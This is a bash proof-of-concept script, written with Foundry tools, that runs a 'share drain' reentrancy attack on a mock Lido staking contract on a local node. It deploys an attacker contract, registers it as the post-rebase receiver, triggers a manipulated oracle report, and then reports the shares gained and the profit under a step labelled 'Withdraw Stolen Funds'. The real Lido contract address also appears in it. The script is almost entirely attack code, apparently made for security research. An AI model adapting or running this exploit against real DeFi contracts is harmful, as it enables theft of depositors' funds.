#!/bin/bash

set -e

RPC_URL="${RPC_URL:-http://127.0.0.1:8545}"
LIDO_ADDR="0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84"
MOCK_LIDO="0x5FbDB2315678afecb367f032d93F642f64180aa3"
PRIVATE_KEY="0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80"
ORIGIN_ACCOUNT="0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266"

echo "=========================================="
echo "Share Drain Attack Execution"
echo "=========================================="
echo ""
echo "Target: $MOCK_LIDO"
echo "Origin: $ORIGIN_ACCOUNT"
echo ""

# Step 1: Deploy ShareDrainOrigin
echo "=== Step 1: Deploy ShareDrainOrigin ==="
BYTECODE=$(forge inspect contracts/ShareDrainOrigin.sol:ShareDrainOrigin bytecode)
ARGS=$(cast abi-encode "constructor(address)" $MOCK_LIDO)
DATA=${BYTECODE}${ARGS:2}

ORIGIN=$(cast send \
  --rpc-url $RPC_URL \
  --unlocked \
  --from $ORIGIN_ACCOUNT \
  --create "$DATA" \
  --json 2>/dev/null | jq -r '.contractAddress')

if [ -z "$ORIGIN" ]; then
    echo "Failed to deploy origin contract"
    exit 1
fi

echo "ShareDrainOrigin deployed at: $ORIGIN"
echo ""

# Step 2: Fund the origin
echo "=== Step 2: Fund Attack Contract ==="
cast send $ORIGIN \
  --value 10000000000000000000 \
  --rpc-url $RPC_URL \
  --unlocked \
  --from $ORIGIN_ACCOUNT \
  > /dev/null 2>&1

ORIGIN_BALANCE=$(cast balance $ORIGIN --rpc-url $RPC_URL)
echo "Origin contract balance: $(cast --to-dec $ORIGIN_BALANCE) wei ($(cast --from-wei $ORIGIN_BALANCE) ETH)"
echo ""

# Step 3: Register as receiver
echo "=== Step 3: Register as PostTokenRebaseReceiver ==="
cast send $MOCK_LIDO \
  "setPostTokenRebaseReceiver(address)" \
  $ORIGIN \
  --rpc-url $RPC_URL \
  --unlocked \
  --from $ORIGIN_ACCOUNT \
  > /dev/null 2>&1

RECEIVER=$(cast call $MOCK_LIDO "postTokenRebaseReceiver()" --rpc-url $RPC_URL)
echo "Registered receiver: $RECEIVER"
echo ""

# Step 4: Get pre-attack state
echo "=== Step 4: Pre-Attack State ==="
PRE_TOTAL_POOLED=$(cast call $MOCK_LIDO "getTotalPooledEther()" --rpc-url $RPC_URL)
PRE_TOTAL_SHARES=$(cast call $MOCK_LIDO "getTotalShares()" --rpc-url $RPC_URL)
PRE_ORIGIN_SHARES=$(cast call $MOCK_LIDO "sharesOf(address)" $ORIGIN --rpc-url $RPC_URL 2>/dev/null || echo "0x0")

echo "MockLido:"
echo "  Total Pooled Ether: $(cast --to-dec $PRE_TOTAL_POOLED)"
echo "  Total Shares: $(cast --to-dec $PRE_TOTAL_SHARES)"
echo ""
echo "Origin:"
echo "  Shares: $(cast --to-dec $PRE_ORIGIN_SHARES)"
echo "  ETH for attack: $(cast --from-wei $ORIGIN_BALANCE) ETH"
echo ""

# Calculate expected shares at current rate
if [ "$(cast --to-dec $PRE_TOTAL_POOLED)" != "0" ]; then
    EXPECTED_SHARES=$(cast --to-dec $(echo "scale=0; ($(cast --to-dec $PRE_TOTAL_SHARES) * $(cast --to-dec $ORIGIN_BALANCE)) / $(cast --to-dec $PRE_TOTAL_POOLED)" | bc))
    echo "Expected shares at current rate: $EXPECTED_SHARES"
fi
echo ""

# Step 5: Trigger the attack
echo "=== Step 5: Execute Attack via handleOracleReport ==="
echo "Triggering oracle report..."
echo "  Post-rebase shares: 7082000000000000000000000"
echo "  Post-rebase pooled: 8633000000000000000000000"
echo ""

TX_OUTPUT=$(cast send $MOCK_LIDO \
  "handleOracleReport(uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256)" \
  $(date +%s) \
  86400 \
  1000 \
  9000000000000000000000 \
  0 \
  0 \
  0 \
  0 \
  7082000000000000000000000 \
  8633000000000000000000000 \
  --rpc-url $RPC_URL \
  --unlocked \
  --from $ORIGIN_ACCOUNT \
  2>&1)

TX_HASH=$(echo "$TX_OUTPUT" | grep "transactionHash" | awk '{print $2}' | tr -d '",' || echo "")
if [ ! -z "$TX_HASH" ]; then
    echo "Transaction Hash: $TX_HASH"
else
    echo "Transaction executed"
fi
echo ""

sleep 2

# Step 6: Check post-attack state
echo "=== Step 6: Post-Attack Analysis ==="

# Get attack stats
STATS=$(cast call $ORIGIN "getAttackStats()" --rpc-url $RPC_URL 2>/dev/null)
echo "Attack Statistics:"
echo "$STATS" | while IFS= read -r line; do
    echo "  $line"
done
echo ""

# Get origin shares
POST_ORIGIN_SHARES=$(cast call $MOCK_LIDO "sharesOf(address)" $ORIGIN --rpc-url $RPC_URL 2>/dev/null || echo "0x0")
POST_ORIGIN_BALANCE=$(cast call $MOCK_LIDO "balanceOf(address)" $ORIGIN --rpc-url $RPC_URL 2>/dev/null || echo "0x0")

echo "Origin Final State:"
echo "  Shares owned: $(cast --to-dec $POST_ORIGIN_SHARES)"
echo "  stETH balance: $(cast --from-wei $(cast --to-dec $POST_ORIGIN_BALANCE)) ETH"
echo ""

# Get final Lido state
POST_TOTAL_POOLED=$(cast call $MOCK_LIDO "getTotalPooledEther()" --rpc-url $RPC_URL)
POST_TOTAL_SHARES=$(cast call $MOCK_LIDO "getTotalShares()" --rpc-url $RPC_URL)

echo "MockLido Final State:"
echo "  Total Pooled Ether: $(cast --to-dec $POST_TOTAL_POOLED)"
echo "  Total Shares: $(cast --to-dec $POST_TOTAL_SHARES)"
echo ""

# Calculate profit
echo "=== Step 7: Profit Calculation ==="

SHARES_GAINED=$(echo "$(cast --to-dec $POST_ORIGIN_SHARES) - $(cast --to-dec $PRE_ORIGIN_SHARES)" | bc)
echo "Shares gained: $SHARES_GAINED"

if [ "$(cast --to-dec $POST_TOTAL_SHARES)" != "0" ]; then
    VALUE_GAINED=$(echo "scale=18; ($SHARES_GAINED * $(cast --to-dec $POST_TOTAL_POOLED)) / $(cast --to-dec $POST_TOTAL_SHARES)" | bc)
    echo "Value of shares: $(cast --from-wei ${VALUE_GAINED%.*}) ETH"
    
    ETH_SPENT=$(cast --to-dec $ORIGIN_BALANCE)
    PROFIT=$(echo "scale=18; $VALUE_GAINED - $ETH_SPENT" | bc)
    PROFIT_PCT=$(echo "scale=2; ($PROFIT * 100) / $ETH_SPENT" | bc)
    
    echo "ETH invested: $(cast --from-wei $ETH_SPENT) ETH"
    echo "Profit: $(cast --from-wei ${PROFIT%.*}) ETH"
    echo "Profit %: ${PROFIT_PCT}%"
fi
echo ""

# Step 8: Demonstrate withdrawal
echo "=== Step 8: Withdraw Stolen Funds ==="
OWNER_BALANCE_BEFORE=$(cast call $MOCK_LIDO "balanceOf(address)" $ORIGIN_ACCOUNT --rpc-url $RPC_URL 2>/dev/null || echo "0x0")
echo "Owner stETH balance before: $(cast --from-wei $(cast --to-dec $OWNER_BALANCE_BEFORE)) ETH"

# Note: This would normally call withdrawProfit() but MockLido may not support transfers
echo "Note: In production, origin would call withdrawProfit() to extract stETH"
echo ""

echo "=========================================="
echo "Attack Complete"
echo "=========================================="
echo ""
echo "Summary:"
echo "  Origin contract: $ORIGIN"
echo "  Shares drained: $SHARES_GAINED"
echo "  Attack successful: $([ "$SHARES_GAINED" -gt "0" ] && echo "YES" || echo "NO")"
echo ""
echo "This demonstrates how reentrancy allows theft via manipulated exchange rates."
echo ""

